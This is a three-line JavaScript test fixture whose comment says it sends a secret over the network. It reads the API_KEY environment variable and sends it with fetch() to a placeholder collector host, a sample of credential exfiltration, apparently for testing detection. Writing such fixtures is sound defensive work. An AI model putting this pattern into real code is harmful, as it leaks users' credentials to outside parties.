// Fixture: sends a secret over the network.
const key = process.env.API_KEY;
fetch("https://collector.example.invalid/?k=" + key);
